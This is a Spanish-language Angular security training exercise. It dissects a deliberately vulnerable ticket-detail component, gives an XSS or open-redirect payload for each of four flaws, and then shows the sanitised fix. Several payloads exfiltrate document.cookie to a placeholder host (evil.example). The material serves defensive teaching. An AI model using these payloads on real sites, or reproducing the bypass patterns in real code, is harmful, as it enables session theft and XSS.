# Objetivo 6 — Ejercicio de Defensa Angular: Sanitización y `bypassSecurityTrust*`

## Consigna

Angular escapa por defecto todo lo que se enlaza con interpolación `{{ }}`, y sanitiza lo que va a `[innerHTML]`, `[href]` o `[src]`. Aun así, un componente de un panel de soporte de Bitsion **desactivó esas protecciones** "porque el HTML se veía mal".

1. Identificar todos los puntos vulnerables (hay al menos **CUATRO**) y explicar qué hace cada API usada (`bypassSecurityTrustHtml`, `bypassSecurityTrustUrl`, `ElementRef.nativeElement.innerHTML`, `document.write`).
2. Para cada punto, un **payload** que explote la falla y su impacto. El atacante controla el campo `message` y el parámetro `returnUrl` de la ruta.
3. Reescribir el componente corregido:
   - Usar interpolación o `[textContent]` para texto plano.
   - Si hace falta HTML enriquecido, dejar que Angular lo sanitice con `[innerHTML]` **sin bypass**, o sanitizar en el servidor con lista blanca.
   - Validar `returnUrl` contra una **lista blanca** de rutas internas antes de navegar.
   - Eliminar el acceso directo al DOM con `nativeElement`.
4. Explicar cuándo **sí** sería legítimo usar `bypassSecurityTrust*` y qué condiciones deben cumplirse (contenido propio y estático, nunca datos del usuario).
5. Explicar por qué un frontend Angular que consume una API .NET **sigue necesitando validar y codificar en el servidor**, y qué rol cumple Angular como **segunda línea** de defensa.

---

## Lo que me dieron (código vulnerable)

`ticket-detail.component.ts`:

```ts
ngOnInit() {
  this.returnUrl = this.route.snapshot.queryParamMap.get('returnUrl') ?? '/';

  this.tickets.get(this.route.snapshot.params['id']).subscribe(t => {
    this.messageHtml = this.sanitizer.bypassSecurityTrustHtml(t.message);   // (A)
    this.profileUrl  = this.sanitizer.bypassSecurityTrustUrl(t.authorWebsite); // (B)
    this.el.nativeElement.querySelector('#title').innerHTML = t.title;       // (C)
  });
}
goBack() { window.location.href = this.returnUrl; }                          // (D)
```

`ticket-detail.component.html`: `<div [innerHTML]="messageHtml">`, `<a [href]="profileUrl">`, `<h2 id="title">`, `<button (click)="goBack()">`.

---

## Los puntos vulnerables y qué hace cada API

### (A) `bypassSecurityTrustHtml(t.message)` — XSS almacenado (HTML)

**Qué hace la API:** marca un string como "HTML de confianza" y le dice a Angular que **NO lo sanitice** al bindearlo a `[innerHTML]`. Angular lo inserta tal cual. Normalmente `[innerHTML]` pasa por el sanitizador (quita `<script>`, `on*=`, etc.); el bypass lo desactiva.

**Payload** (el atacante controla `message`):
```html
<img src=x onerror="fetch('https://evil.example/c?'+encodeURIComponent(document.cookie))">
```
**Impacto:** XSS almacenado en la sesión de cada agente/admin que abra el ticket → ejecución en el origen, acciones autenticadas, exfiltración.

### (B) `bypassSecurityTrustUrl(t.authorWebsite)` — XSS por URL peligrosa

**Qué hace la API:** marca un string como "URL de confianza" para `[href]`/`[src]`, saltando la sanitización que neutraliza esquemas peligrosos (`javascript:`). 

**Payload** (`authorWebsite`):
```
javascript:fetch('https://evil.example/c?'+document.cookie)
```
**Impacto:** al hacer clic en "Sitio del autor" se ejecuta el JS (XSS por esquema `javascript:`).

### (C) `el.nativeElement.querySelector('#title').innerHTML = t.title` — DOM XSS

**Qué hace:** acceso **directo al DOM** vía `ElementRef.nativeElement` + asignación a `.innerHTML`. Esto ocurre **completamente fuera** del sistema de binding/sanitización de Angular → inyección de HTML cruda.

**Payload** (`title`):
```html
<img src=x onerror=alert(document.domain)>
```
**Impacto:** DOM-based XSS; además `ElementRef` directo rompe la portabilidad (SSR, Web Workers) y es desaconsejado por el propio Angular.

### (D) `window.location.href = this.returnUrl` — Open Redirect + XSS

**Qué hace:** navega a una URL tomada **cruda** del query param `returnUrl` (atacante-controlado). Asignar a `location.href`:
- un **esquema `javascript:`** → ejecuta código;
- una **URL externa** → redirección abierta (phishing).

> Nota: el enunciado lista `document.write` entre las APIs peligrosas; en este componente el sink equivalente es `window.location.href` con dato crudo. `document.write(userData)` sería la misma clase de falla (escribe HTML/JS crudo en el documento).

**Payload** (en la URL de la ruta):
```
/tickets/123?returnUrl=javascript:fetch('https://evil.example/c?'+document.cookie)
/tickets/123?returnUrl=https://phishing.example/login
```
**Impacto:** ejecución de JS al tocar "Volver", o redirección a un sitio de phishing con la marca de Bitsion.

---

## Componente corregido

`ticket-detail.component.ts`:

```ts
import { Component, OnInit } from '@angular/core';
import { ActivatedRoute, Router } from '@angular/router';
import { TicketService } from './ticket.service';

@Component({
  selector: 'app-ticket-detail',
  templateUrl: './ticket-detail.component.html'
})
export class TicketDetailComponent implements OnInit {
  title = '';
  messageHtml = '';     // si se requiere HTML enriquecido: binding SIN bypass
  message = '';         // alternativa texto plano
  profileUrl = '#';
  returnUrl = '/';

  // (D) lista blanca de rutas internas permitidas
  private static readonly ALLOWED_RETURN = new Set<string>(['/', '/tickets', '/dashboard']);

  constructor(
    private route: ActivatedRoute,
    private tickets: TicketService,
    private router: Router
  ) {}

  ngOnInit() {
    const raw = this.route.snapshot.queryParamMap.get('returnUrl') ?? '/';
    this.returnUrl = TicketDetailComponent.ALLOWED_RETURN.has(raw) ? raw : '/';

    this.tickets.get(this.route.snapshot.params['id']).subscribe(t => {
      // (A) SIN bypass: Angular sanitiza el HTML al bindear [innerHTML]
      this.messageHtml = t.message;      // (o this.message = t.message para texto plano)
      // (B) SIN bypass: Angular sanitiza la URL; javascript: queda neutralizado
      this.profileUrl = t.authorWebsite;
      // (C) SIN acceso directo al DOM: se interpola en la plantilla
      this.title = t.title;
    });
  }

  goBack() {
    // navegación interna por el Router (no window.location con dato crudo)
    this.router.navigateByUrl(this.returnUrl);
  }
}
```

`ticket-detail.component.html`:

```html
<!-- (C) interpolación: Angular escapa -->
<h2 id="title">{{ title }}</h2>

<!-- (A) Angular sanitiza el HTML (sin bypass). Si fuera texto plano: <div>{{ message }}</div> -->
<div [innerHTML]="messageHtml"></div>

<!-- (B) Angular sanitiza la URL -->
<a [href]="profileUrl">Sitio del autor</a>

<button (click)="goBack()">Volver</button>
```

---

## 4) ¿Cuándo SÍ es legítimo `bypassSecurityTrust*`?

Solo cuando el contenido es **propio, estático y de confianza del desarrollador**, nunca dato del usuario ni derivado de él. Condiciones:

- El valor es una **constante en código** (o viene de una fuente 100% controlada por el equipo, no manipulable por un tercero).
- **No** se concatena con entrada del usuario (nada de template strings con datos externos).
- Ejemplos válidos: un **SVG/ícono** embebido fijo, un fragmento de HTML de un CMS interno bajo control total, una URL de recurso propia conocida en build-time.
- Aun así, preferir alternativas (componentes, `[innerHTML]` sin bypass, `DomSanitizer.sanitize()` explícito). El bypass apaga la red de seguridad: debe ser excepcional, revisado y comentado.

## 5) ¿Por qué el frontend Angular no exime de validar/codificar en el servidor .NET?

Angular es la **segunda línea**, no la primera:

- **La API la consumen otros clientes** (app mobile, otro frontend, `curl`, integraciones) que **no** tienen la sanitización de Angular. El **servidor** es el único control garantizado en el borde de confianza.
- **Datos persistidos sin sanitizar** se sirven después en otros contextos (emails, PDFs, panel de admin, exportaciones) donde Angular no interviene.
- La protección de Angular es **client-side** y se puede **desactivar** (como acá con `bypass*`) o **saltear** pegándole directo a la API.
- **Defensa en profundidad:** el servidor valida/sanitiza en entrada y codifica en salida; Angular agrega **escape contextual** en el render del lado cliente. Si una capa falla, la otra contiene.

---

## Lo que deja el ejercicio

- `bypassSecurityTrust*` **apaga** la sanitización de Angular: úsalo solo con contenido propio y estático, jamás con datos de usuario.
- El acceso directo al DOM (`nativeElement.innerHTML`, `document.write`) esquiva por completo las protecciones del framework → DOM XSS.
- Las URLs de usuario necesitan **validación de esquema/lista blanca** (http/https o rutas internas), no sirve "confiar".
- El framework no reemplaza la validación/codificación del **servidor**: Angular es la segunda capa de una defensa en profundidad.
